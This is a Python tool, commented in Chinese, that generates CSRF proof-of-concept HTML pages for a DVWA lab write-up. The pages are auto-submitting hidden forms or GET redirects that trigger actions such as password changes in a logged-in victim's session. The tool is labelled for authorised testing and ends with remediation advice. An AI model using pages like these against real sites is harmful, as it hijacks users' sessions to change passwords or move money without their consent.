#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CSRF PoC 生成器（配套 web/csrf-dvwa.md）

原理：浏览器发跨站请求时会自动带上目标站点的 Cookie，
如果目标没有 CSRF Token / SameSite 防护，攻击页面就能替用户"无感"提交操作。

用法：
  python csrf_poc_generator.py -u http://target/change_pwd -m POST \
      -d new_password=hacked -d confirm=hacked --out poc.html

生成的 poc.html 双击打开（受害者处于登录态时访问）即自动提交。
仅用于授权测试。
"""
import argparse
import html


def build_html(url: str, method: str, fields: list, enctype: str) -> str:
    inputs = "\n".join(
        f'    <input type="hidden" name="{html.escape(k)}" value="{html.escape(v)}">'
        for k, v in fields
    )
    if method == "GET":
        sep = "&" if "?" in url else "?"
        qs = "&".join(f"{html.escape(k)}={html.escape(v)}" for k, v in fields)
        body = f'  <script>location="{url}{sep}{qs}";</script>'
        note = "GET 型 CSRF：直接跳转带参 URL 即可"
    else:
        body = f"""  <form id="f" action="{html.escape(url)}" method="POST" enctype="{enctype}">
{inputs}
  </form>
  <script>document.getElementById("f").submit();</script>"""
        note = "POST 型 CSRF：隐藏表单自动提交"
    return f"""<!DOCTYPE html>
<html>
<head><meta charset="utf-8"><title>CSRF PoC</title></head>
<body>
  <h3>CSRF PoC — {note}</h3>
  <p>仅供授权测试。受害者在登录态下打开本页面，操作会被自动发起。</p>
{body}
</body>
</html>"""


def main():
    ap = argparse.ArgumentParser(description="CSRF PoC 生成器（仅授权测试）")
    ap.add_argument("-u", "--url", required=True, help="目标操作接口")
    ap.add_argument("-m", "--method", default="POST", choices=["GET", "POST"])
    ap.add_argument("-d", "--data", action="append", required=True,
                    help="k=v，可多次")
    ap.add_argument("--enctype", default="application/x-www-form-urlencoded",
                    choices=["application/x-www-form-urlencoded", "multipart/form-data", "text/plain"])
    ap.add_argument("--out", help="输出文件，默认打印到终端")
    args = ap.parse_args()

    fields = [kv.split("=", 1) for kv in args.data]
    poc = build_html(args.url, args.method, fields, args.enctype)

    if args.out:
        with open(args.out, "w", encoding="utf-8") as f:
            f.write(poc)
        print(f"[+] PoC 已写入 {args.out}")
    else:
        print(poc)

    print("""
[!] 判定成功的标准：受害者登录态下打开 PoC，操作真的被执行（改密/转账/发帖）。
[!] 修复：服务端校验 CSRF Token（随机、一次性、绑定会话）+ Cookie 加 SameSite=Lax/Strict。""")


if __name__ == "__main__":
    main()
